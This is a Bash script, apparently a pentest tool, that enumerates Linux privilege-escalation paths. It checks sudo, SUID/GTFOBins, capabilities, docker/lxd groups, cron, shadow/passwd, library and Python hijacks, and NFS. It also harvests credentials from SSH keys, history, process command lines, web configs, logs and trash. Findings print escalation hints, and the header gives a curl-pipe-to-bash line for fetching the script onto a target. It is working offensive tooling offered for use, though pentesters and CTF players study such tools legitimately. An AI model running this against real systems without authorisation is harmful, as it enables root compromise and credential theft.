#!/bin/bash
# cheat-enum.sh - focused Linux privesc enumerator, mirrors the isuk4 Linux PrivEsc cheatsheet.
# Only checks the cheatsheet's vectors, tags each hit, flags what actually escalates. No LinPEAS firehose.
#
#   fast pass:  bash cheat-enum.sh
#   deep pass:  bash cheat-enum.sh --deep        # adds full cred/file crawl across /
#   from Kali:  curl -s http://<IP>/cheat-enum.sh | bash          (add -s --deep via: ... | bash -s -- --deep)
#
# GTFOBins is matched offline from an embedded list (no internet needed on the target).

DEEP=0; [ "$1" = "--deep" ] && DEEP=1
G="\033[32m"; Y="\033[33m"; C="\033[36m"; D="\033[90m"; R="\033[31m"; X="\033[0m"
HITS=""
sec(){ printf "\n\n${C}==== %s ====${X}\n\n" "$1"; }
hit(){ printf "  ${G}[%s] %s${X}\n" "$1" "$2"; HITS="$HITS $1"; }
note(){ printf "  ${D}%s${X}\n" "$1"; }
warn(){ printf "  ${R}%s${X}\n" "$1"; }
gap(){ printf "\n"; }
# one-line action per tag, for the summary
label(){ case "$1" in
  SUDO) echo "sudo -l: GTFOBins / NOPASSWD / writable sudoers -> root";;
  SUID) echo "GTFOBins SUID binary -> root";;
  CAP)  echo "file capability (cap_setuid/dac_*) -> root";;
  GROUP)echo "privileged group (docker/lxd/disk/adm) -> root";;
  DOCKER)echo "writable docker socket -> root via container";;
  SHADOW)echo "/etc/shadow readable/writable or backup -> crack/overwrite";;
  PASSWD)echo "/etc/passwd writable or inline hashes -> add root user";;
  CRON) echo "writable script/dir a root cron runs -> inject payload";;
  SO)   echo "SUID .so hijack (writable RUNPATH / missing lib)";;
  PYHIJACK)echo "sudo python: writable module / sys.path -> root";;
  LDPRELOAD)echo "sudo env_keep LD_PRELOAD -> root.so";;
  LDPATH)echo "sudo env_keep LD_LIBRARY_PATH -> lib hijack";;
  PYPATH)echo "sudo keeps PYTHONPATH/SETENV -> module hijack";;
  SGID) echo "GTFOBins SGID binary";;
  NFS)  echo "no_root_squash export -> drop a SUID root binary";;
  LOGROTATE)echo "writable log + logrotate(root) -> logrotten";;
  TMUX) echo "root tmux socket -> attach";;
  WRITABLE)echo "root-owned world-writable file";;
  CREDS)echo "creds in keys/history/cmdline/configs -> reuse (then sudo/su)";;
  CONTAINER)echo "inside a container - escape target (sock/caps/mounts)";;
  K8S)  echo "readable Kubernetes service-account token";;
  *) echo "";; esac; }
ME=$(id -un 2>/dev/null); MYGROUPS=$(id -Gn 2>/dev/null)

# GTFOBins binaries abusable via SUID or sudo (offline subset - the ones that actually come up)
GTFO="aa-exec ab agetty alpine ar aria2c arj arp as ascii-xfr ash aspell atobm awk base32 base64 basenc basez bash bc bconsole bridge busctl busybox bzip2 cabal capsh cat chmod choom chown chroot clamscan cmp column comm cp cpio cpulimit csh csplit csvtool cupsfilter curl cut dash date dd debugfs dialog diff dig distcc dmsetup dosbox dpkg dvips ed efax emacs env eqn espeak expand expect file find flock fmt fold gawk gcc gdb genie genisoimage ghc ghci gimp ginsh git grep gtester gzip hd head hexdump highlight hping3 iconv install ionice ip ispell jjs join journalctl jq jrunscript julia ksh ld.so less links logsave look lua make mawk more mosquitto msgattrib msgcat msgconv msgfilter msgmerge msguniq multitime mv mysql nano nasm nawk nc ncftp nft nice nl nm nmap node nohup nroff nsenter octave od openssl openvpn pandoc paste pdftex perl pexec pg php pic pico pip pkexec pr pry psql ptx python python3 rake readelf red redcarpet restic rev rlwrap rpm rpmquery rsync ruby run-mailcap run-parts rview rvim sash scanmem scp screen script sed service setarch setfacl setlock sftp sg shuf slsh smbclient snap socat soelim softlimit sort split sqlite3 ss ssh ssh-agent ssh-keygen ssh-keyscan sshpass start-stop-daemon stdbuf strace strings su sudo sysctl systemctl tac tail tar taskset tbl tclsh tcpdump tdbtool tee terraform tex tftp tic time timeout tmux troff ul unexpand uniq unshare unsquashfs unzip update-alternatives uudecode uuencode vagrant valgrind vi view vigr vim vimdiff vipw w3m wall watch wc wget whiptail wish xargs xdotool xmodmap xmore xpad xxd xz yash zip zsh zsoelim"
# standard SUID that ship with the OS - not a finding on their own (reduces noise)
STDSUID="su sudo mount umount passwd chsh chfn newgrp gpasswd ping ping6 fusermount fusermount3 ntfs-3g dbus-daemon-launch-helper polkit-agent-helper-1 ssh-keysign Xorg snap-confine unix_chkpwd pam_timestamp_check at expiry chage"

printf "$Y"; cat <<'EOF'
          _____________
         |   isuk4     |
         |_____________|
                |
         .------'------.
        /   (o)   (o)   \
       |       <>        |
        \    cheat-enum  /
         '-------------'
         /  \       /  \
        |__|         |__|
        capybara privesc
EOF
printf "$X"
printf "${Y}whoami: %s   groups: %s   deep=%s${X}\n" "$ME" "$MYGROUPS" "$DEEP"
[ "$(id -u)" = "0" ] && warn "You are UID 0 (root). Writable/SUID results reflect root - run as the low-priv user you're escalating FROM."
printf "${D}KEY: green [X] = exploitable finding (work it)  |  grey = context/info, not a finding${X}\n"
# cache the SUID list ONCE (used by the SUID, pkexec and .so-hijack checks - one filesystem walk, not three)
SUIDS=$(find / -perm -4000 -type f 2>/dev/null)

# ================= OS / KERNEL =================
sec "OS / kernel (version -> match exploits offline)"
note "$(cat /etc/os-release 2>/dev/null | grep -E '^(PRETTY_NAME|VERSION)=' | tr '\n' ' ')"
note "kernel: $(uname -a)"
note "package inventory: run with --deep to dump dpkg/rpm versions for offline CVE matching (linux-exploit-suggester)"
# in-container?
if [ -f /.dockerenv ] || grep -qiE 'docker|lxc|kubepods' /proc/1/cgroup 2>/dev/null; then hit CONTAINER "inside a container (dockerenv/cgroup) - escape target, check docker.sock / caps / mounts"; fi
if [ -r /run/secrets/kubernetes.io/serviceaccount/token ] || [ -r /var/run/secrets/kubernetes.io/serviceaccount/token ]; then hit K8S "readable Kubernetes service-account token present"; fi

# ================= SUDO =================
sec "sudo rights / version"
SUDOV=$(sudo -V 2>/dev/null | head -1 | grep -oE '[0-9]+\.[0-9]+\.[0-9]+[A-Za-z0-9]*')
[ -n "$SUDOV" ] && note "sudo version: $SUDOV  (Baron Samedit CVE-2021-3156 affects < 1.9.5p2; CVE-2023-22809 -e via sudoedit)"
SUDOL=$(sudo -n -l 2>/dev/null)
if [ -n "$SUDOL" ]; then
  echo "$SUDOL" | grep -qi 'NOPASSWD' && hit SUDO "NOPASSWD entries present (no password needed):"
  echo "$SUDOL" | grep -qiE '\(ALL(\s*:\s*ALL)?\)\s*ALL' && hit SUDO "you can run ALL commands as root -> sudo su"
  echo "$SUDOL" | grep -qi 'env_keep.*LD_PRELOAD' && hit LDPRELOAD "sudo env_keep has LD_PRELOAD -> build root.so (cheatsheet 3.2)"
  echo "$SUDOL" | grep -qi 'env_keep.*LD_LIBRARY_PATH' && hit LDPATH "sudo env_keep has LD_LIBRARY_PATH -> hijack a loaded lib (cheatsheet 3.3)"
  echo "$SUDOL" | grep -qiE 'env_keep.*PYTHONPATH|SETENV' && hit PYPATH "sudo keeps PYTHONPATH / SETENV -> PYTHONPATH hijack (cheatsheet 3.6)"
  # cross-ref each allowed binary with GTFOBins
  for b in $(echo "$SUDOL" | grep -oE '/[^ ,]+' | xargs -r -n1 basename 2>/dev/null | sort -u); do
    echo " $GTFO " | grep -q " $b " && hit SUDO "sudo-allowed GTFOBins binary: $b -> gtfobins.github.io/gtfobins/$b (use its 'sudo' method)"
  done
  echo "$SUDOL" | sed 's/^/    /' | while read -r l; do note "$l"; done
else
  note "sudo -n -l: nothing (or password required)"
fi

# ================= SUID / SGID =================
# Detected = GTFOBins name match. Non-detected (non-default) SUID are shown too (yellow), because one may be
# a RENAMED GTFOBins binary or a custom suid - renamed copies are unmasked by hashing vs the real binaries.
sec "SUID / SGID binaries"
HASH=$(command -v sha256sum || command -v md5sum || command -v sha1sum)
nonstd=""
for f in $SUIDS; do
  b=$(basename "$f")
  if echo " $STDSUID " | grep -q " $b "; then continue   # expected default (su/sudo/mount/passwd...), skip
  elif echo " $GTFO " | grep -q " $b "; then hit SUID "GTFOBins SUID: $f -> gtfobins.github.io/gtfobins/$b (suid method = root)"
  else nonstd="$nonstd $f"; fi
done
# the non-detected list: unmask renamed GTFOBins copies by hash, else surface for manual review
for f in $nonstd; do
  m=""
  if [ -n "$HASH" ]; then
    fh=$("$HASH" "$f" 2>/dev/null | cut -d' ' -f1)
    if [ -n "$fh" ]; then
      for g in $GTFO; do p=$(command -v "$g" 2>/dev/null); { [ -n "$p" ] && [ -f "$p" ]; } || continue
        [ "$("$HASH" "$p" 2>/dev/null | cut -d' ' -f1)" = "$fh" ] && { m="$g"; break; }; done
    fi
  fi
  if [ -n "$m" ]; then hit SUID "RENAMED GTFOBins SUID: $f = copy of '$m' -> gtfobins.github.io/gtfobins/$m (suid method = root)"
  else warn "non-detected SUID - verify manually (custom binary; test for cmd-exec/file-read/write): $f"; fi
done
echo "$SUIDS" | grep -q '/pkexec$' && hit SUID "pkexec is SUID -> PwnKit (CVE-2021-4034) if unpatched polkit"
# SGID GTFOBins
for f in $(find / -perm -2000 -type f 2>/dev/null); do
  b=$(basename "$f"); echo " $GTFO " | grep -q " $b " && hit SGID "GTFOBins SGID: $f -> gtfobins.github.io/gtfobins/$b"
done

# ================= CAPABILITIES =================
sec "File capabilities"
# process substitution (not a pipe) so hit's HITS update survives into the SUMMARY
while read -r line; do
  case "$line" in
    *cap_setuid*|*cap_setgid*) hit CAP "$line  -> setuid(0) via this binary = root" ;;
    *cap_dac_override*|*cap_dac_read_search*) hit CAP "$line  -> read/overwrite any file (e.g. /etc/shadow)" ;;
    *cap_sys_admin*|*cap_sys_ptrace*|*cap_sys_module*) hit CAP "$line  -> powerful cap, likely root" ;;
    *cap_chown*|*cap_fowner*) hit CAP "$line  -> change ownership/perms of any file" ;;
    *) note "$line" ;;
  esac
done < <(getcap -r / 2>/dev/null)

# ================= PRIVILEGED GROUPS =================
sec "Privileged group membership"
for g in docker lxd lxc disk adm sudo wheel shadow video; do
  echo " $MYGROUPS " | grep -q " $g " && case "$g" in
    docker) hit GROUP "in 'docker' -> docker run -v /:/mnt --rm -it alpine chroot /mnt sh (cheatsheet 4.1)" ;;
    lxd|lxc) hit GROUP "in '$g' -> import alpine image, privileged container, mount host / (cheatsheet 4.3)" ;;
    disk)   hit GROUP "in 'disk' -> debugfs /dev/sdaX, read/write any file incl /etc/shadow (cheatsheet 4.4)" ;;
    adm)    hit GROUP "in 'adm' -> read all /var/log, hunt creds/tokens (cheatsheet 4.5)" ;;
    sudo|wheel) hit GROUP "in '$g' -> you can sudo (check sudo -l above)" ;;
    shadow) hit GROUP "in 'shadow' -> /etc/shadow is readable, crack hashes" ;;
    *) note "in group: $g" ;;
  esac
done
# exposed docker socket (no group needed)
for s in $(find / -name '*.sock' 2>/dev/null | grep -i docker); do
  [ -w "$s" ] && hit DOCKER "writable docker socket: $s -> docker -H unix://$s run --privileged -v /:/h ... (cheatsheet 4.2)"
done

# ================= CRON =================
sec "Cron: writable script/dir a root job runs"
SCR=$(grep -rhoE '/[^[:space:]]+\.(sh|py|pl|rb)' /etc/crontab /etc/cron.d/ 2>/dev/null | sort -u)
for s in $SCR; do
  if [ -w "$s" ]; then hit CRON "cron script writable: $s -> inject payload, waits for root cron"
  else d=$(dirname "$s"); [ -w "$d" ] && hit CRON "cron script DIR writable: $d (for $s) -> replace the script"; fi
done
for d in /etc/cron.d /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly /var/spool/cron/crontabs; do
  [ -w "$d" ] && hit CRON "cron dir writable: $d -> drop a job"
done
grep -E '^PATH=' /etc/crontab 2>/dev/null | grep -qE '(^|:)(/tmp|/home|\.)(:|$)' && hit CRON "relative/writable PATH in /etc/crontab -> PATH hijack a cron command"

# ================= SENSITIVE FILES =================
sec "Sensitive files (passwd/shadow/sudoers)"
[ -w /etc/passwd ]  && hit PASSWD "/etc/passwd is WRITABLE -> add a root user (openssl passwd)"
[ -w /etc/shadow ]  && hit SHADOW "/etc/shadow is WRITABLE -> overwrite root hash"
[ -r /etc/shadow ]  && hit SHADOW "/etc/shadow is READABLE -> dump + crack (unshadow | john)"
[ -w /etc/sudoers ] && hit SUDO "/etc/sudoers is WRITABLE -> grant yourself ALL"
awk -F: '($2!="x"&&$2!="*"&&$2!="!"&&$2!=""){print}' /etc/passwd 2>/dev/null | grep -q . && hit PASSWD "/etc/passwd contains inline password hashes -> crack them"
# backup copies of sensitive files
ls -la /var/backups 2>/dev/null | grep -iE 'shadow|passwd|group|gshadow' | while read -r l; do note "/var/backups: $l"; done
for b in /var/backups/shadow.bak /var/backups/passwd.bak /var/backups/gshadow.bak /etc/shadow- /etc/passwd- /etc/shadow.bak /etc/passwd.bak; do
  [ -r "$b" ] && hit SHADOW "readable sensitive backup: $b -> may contain hashes"
done

# ================= NFS / LOGROTATE / TMUX =================
sec "NFS / logrotate / tmux"
while read -r l; do hit NFS "no_root_squash export: $l -> mount, drop a SUID root binary (cheatsheet NFS)"; done < <(grep -s no_root_squash /etc/exports 2>/dev/null | grep -v '^#')
LR=$(logrotate --version 2>/dev/null | head -1 | grep -oE '[0-9]+\.[0-9]+\.[0-9]+')
[ -n "$LR" ] && note "logrotate $LR (logrotten: 3.8.6/3.11.0/3.15.0/3.18.0 and nearby vulnerable)"
# the real precondition: a log file logrotate rotates (as root) that YOU can write
for cfg in /etc/logrotate.conf $(ls /etc/logrotate.d/* 2>/dev/null); do
  [ -r "$cfg" ] || continue
  for lg in $(grep -hE '^[[:space:]]*/' "$cfg" 2>/dev/null | grep -oE '/[^ {"]+'); do
    for f in $lg; do [ -e "$f" ] && [ -w "$f" ] && hit LOGROTATE "writable log rotated by logrotate: $f -> logrotten (logrotate runs as root)"; done
  done
done
ps -eo user,args 2>/dev/null | grep '[t]mux' | grep -q '^root' && hit TMUX "root-owned tmux running -> attach via its -S socket (cheatsheet Tmux hijack)"

# ================= SHARED-OBJECT / RUNPATH (SUID) =================
sec "SUID .so hijack (writable RUNPATH + missing/'not found' libs)"
for f in $SUIDS; do
  rp=$(readelf -d "$f" 2>/dev/null | grep -E 'R(UN)?PATH' | grep -oE '\[[^]]+\]' | tr -d '[]')
  wdir=""
  if [ -n "$rp" ]; then IFS=':'; for d in $rp; do [ -d "$d" ] && [ -w "$d" ] && { hit SO "SUID $f WRITABLE RUNPATH $d -> plant .so (cheatsheet 3.1)"; wdir="$d"; }; done; unset IFS; fi
  # missing libs = phantom .so: name the exact lib to plant (Linux twin of the Windows phantom-DLL check)
  for m in $(ldd "$f" 2>/dev/null | awk '/not found/{print $1}'); do
    if [ -n "$wdir" ]; then hit SO "SUID $f missing lib '$m' + writable RUNPATH $wdir -> plant $wdir/$m (phantom .so = root)"
    else hit SO "SUID $f missing lib '$m' -> plantable if any search dir (RUNPATH=$rp / LD paths / \$ORIGIN) is writable"; fi
  done
done

# ================= PYTHON MODULE HIJACK via sudo (3.4 / 3.5) =================
sec "Python module hijack (sudo python <script>.py)"
if echo "$SUDOL" | grep -iq python; then
  while read -r sp; do
    [ -w "$sp" ] && hit PYHIJACK "sudo-run script WRITABLE: $sp -> edit it directly (cheatsheet 3.4)"
    sd=$(dirname "$sp"); [ -n "$sd" ] && [ -w "$sd" ] && hit PYHIJACK "dir of sudo-run script writable: $sd -> replace $sp"
    if [ -r "$sp" ]; then
      for mod in $(grep -oE '^[[:space:]]*(import|from)[[:space:]]+[a-zA-Z0-9_]+' "$sp" 2>/dev/null | awk '{print $NF}' | sort -u); do
        org=$(python3 -c "import importlib.util as u;s=u.find_spec('$mod');print(s.origin if s and s.origin else '')" 2>/dev/null)
        { [ -n "$org" ] && [ "$org" != "built-in" ]; } || continue
        [ -w "$org" ] && hit PYHIJACK "imported module '$mod' file WRITABLE: $org (cheatsheet 3.4)"
        md=$(dirname "$org"); [ -w "$md" ] && hit PYHIJACK "imported module '$mod' dir writable: $md -> plant $mod.py (cheatsheet 3.4)"
      done
    fi
  done < <(echo "$SUDOL" | grep -iE 'python' | grep -oE '/[^ ]+\.py' | sort -u)
fi
# sys.path precedence (3.5) - a writable dir earlier on the path shadows a real module
if command -v python3 >/dev/null 2>&1; then
  while read -r p; do
    [ -d "$p" ] && [ -w "$p" ] && hit PYHIJACK "writable dir on python3 sys.path: $p -> shadow a module (cheatsheet 3.5)"
  done < <(python3 -c "import sys;[print(x) for x in sys.path if x]" 2>/dev/null)
fi

# ================= FAST CRED SPOTS =================
sec "Quick cred spots (use --deep for full crawl)"
for h in /root /home/*; do [ -r "$h/.ssh" ] && ls "$h/.ssh"/id_* >/dev/null 2>&1 && hit CREDS "readable SSH keys in $h/.ssh"; done
for hf in /root/.bash_history /home/*/.bash_history; do [ -r "$hf" ] && [ -s "$hf" ] && hit CREDS "readable shell history: $hf"; done
find / -maxdepth 4 -name 'authorized_keys' -readable 2>/dev/null | while read -r k; do note "authorized_keys: $k"; done
# creds passed on the command line (any user can read /proc/<pid>/cmdline)
for c in /proc/[0-9]*/cmdline; do
  a=$(tr '\0' ' ' < "$c" 2>/dev/null); [ -z "$a" ] && continue
  echo "$a" | grep -qiE '(password|passwd|secret|api[_-]?key|token)=' && hit CREDS "cmdline secret: $(echo "$a" | cut -c1-150)"
  echo "$a" | grep -qiE '(mysql|mysqldump|mariadb|mysqladmin|mongo|mongosh)([[:space:]]+[^ ]+)* -p[^[:space:]-]' && hit CREDS "db password in cmdline: $(echo "$a" | cut -c1-150)"
done

# ================= LOCAL SERVICES / PORTS =================
sec "Listening ports (local services)"
( ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null ) | grep -E 'LISTEN|:' | grep -E '127\.0\.0\.1|::1|0\.0\.0\.0' | sed 's/^/  /' | while read -r l; do note "$l"; done

# ================= DEEP: cred / file crawl =================
if [ "$DEEP" = "1" ]; then
  sec "DEEP: credential & world-writable crawl"
  # web-app / framework config files - the files a human opens by hand. Listed by path (always), with the
  # cred lines pulled out. Covers config.php / wp-config.php / db_config.php / LocalSettings.php / .env /
  # settings.py / parameters.yml / web.config / appsettings.json etc. across the common web roots.
  webroots="/var/www /var/www/html /srv/www /srv/http /usr/share/nginx/html /opt /home /var/lib/tomcat* /etc/apache2 /etc/nginx"
  credre='(db_?(pass|pwd|user|name|host)|password|passwd|pwd|secret|api[_-]?key|salt|hash|connectionstring|token)[^=:>]{0,15}[=:]'
  while read -r f; do
    [ -r "$f" ] || continue
    hit CREDS "web-app config (read it): $f"
    grep -niE "$credre" "$f" 2>/dev/null | head -8 | while read -r l; do note "      $l"; done
  done < <(find $webroots -maxdepth 6 -type f \( \
      -iname '*config*.php' -o -iname 'LocalSettings.php' -o -iname 'settings*.php' -o -iname 'db*.php' \
      -o -iname 'database.php' -o -iname 'conn*.php' -o -iname 'connection.php' -o -iname 'secret*.php' \
      -o -iname 'cred*.php' -o -iname 'env.php' -o -iname 'parameters.php' \
      -o -iname '.env' -o -iname '.env.*' -o -iname '*.env' -o -iname 'config.ini' -o -iname 'database.ini' \
      -o -iname 'parameters.y*ml' -o -iname 'database.y*ml' -o -iname 'secrets.y*ml' -o -iname 'application.y*ml' -o -iname 'application.properties' \
      -o -iname 'web.config' -o -iname 'appsettings*.json' -o -iname 'config.json' -o -iname 'settings.py' -o -iname 'config.py' \
    \) 2>/dev/null | head -60)
  note "... writable files owned by root (highest value) ..."
  while read -r f; do hit WRITABLE "root-owned world-writable file: $f"; done < <(find / -path /proc -prune -o -type f -perm -o+w -user root -print 2>/dev/null | grep -vE '^/(sys|proc)' | head -40)
  note "... world-writable directories ..."
  while read -r d; do note "world-writable dir: $d"; done < <(find / -path /proc -prune -o -type d -perm -o+w -print 2>/dev/null | grep -vE '^/(tmp|var/tmp|dev|run|sys|proc)$' | head -40)
  note "... readable logs with creds (adm-style) ..."
  while read -r f; do hit CREDS "creds in log: $f"; done < <(grep -rIl --exclude-dir=journal -iE 'pass(word)?|secret|token|api[_-]?key' /var/log 2>/dev/null | head -20)
  note "... *.bak / *.old files ..."
  find / -path /proc -prune -o -type f \( -name '*.bak' -o -name '*.old' \) -readable -print 2>/dev/null | grep -vE '/(usr/share|snap|lib)/' | head -30 | while read -r f; do note "backup file: $f"; done
  # Trash (the Linux "recycle bin") - deleted files often hold creds/notes. .trashinfo gives the original
  # path + deletion date; the matching file under files/ is the actual content you can read/copy out.
  for t in /root/.local/share/Trash /home/*/.local/share/Trash; do
    [ -d "$t/files" ] || continue
    for info in "$t/info/"*.trashinfo; do
      [ -f "$info" ] || continue
      orig=$(grep -a '^Path=' "$info" 2>/dev/null | head -1 | cut -d= -f2-)
      when=$(grep -a '^DeletionDate=' "$info" 2>/dev/null | head -1 | cut -d= -f2-)
      base=$(basename "$info" .trashinfo)
      hit CREDS "trash: ${orig:-$base} (deleted ${when:-?})  [content: $t/files/$base]"
    done
  done
  sec "DEEP: installed packages (versions -> offline CVE matching)"
  if command -v dpkg-query >/dev/null 2>&1; then dpkg-query -W -f='${Package} ${Version}\n' 2>/dev/null | sort | while read -r l; do note "$l"; done
  elif command -v rpm >/dev/null 2>&1; then rpm -qa --qf '%{NAME} %{VERSION}-%{RELEASE}\n' 2>/dev/null | sort | while read -r l; do note "$l"; done
  else note "no dpkg/rpm found"; fi
fi

# ================= SUMMARY =================
sec "SUMMARY - vectors found, best-first"
uniq=$(echo "$HITS" | tr ' ' '\n' | sort -u | grep .)
if [ -n "$uniq" ]; then
  n=$(echo "$uniq" | wc -l | tr -d ' ')
  printf "  ${G}Found %s vector(s) - work them top-down:${X}\n" "$n"
  # best-first: sudo/SUID/caps/groups first, then service-ish vectors, cred hunting, container last
  order="SUDO SUID CAP GROUP DOCKER SHADOW PASSWD CRON SO PYHIJACK LDPRELOAD LDPATH PYPATH SGID NFS LOGROTATE TMUX WRITABLE CREDS CONTAINER K8S"
  for t in $order; do
    echo "$uniq" | grep -qx "$t" && printf "  ${G}-> %-10s %s${X}\n" "$t" "$(label "$t")"
  done
  # safety net: any tag not in the ordered list
  for t in $uniq; do echo " $order " | grep -q " $t " || printf "  ${G}-> %-10s${X}\n" "$t"; done
else
  printf "  ${Y}No cheatsheet vector fired. Re-check sudo -l, SUID/GTFOBins, caps, and run --deep.${X}\n"
fi
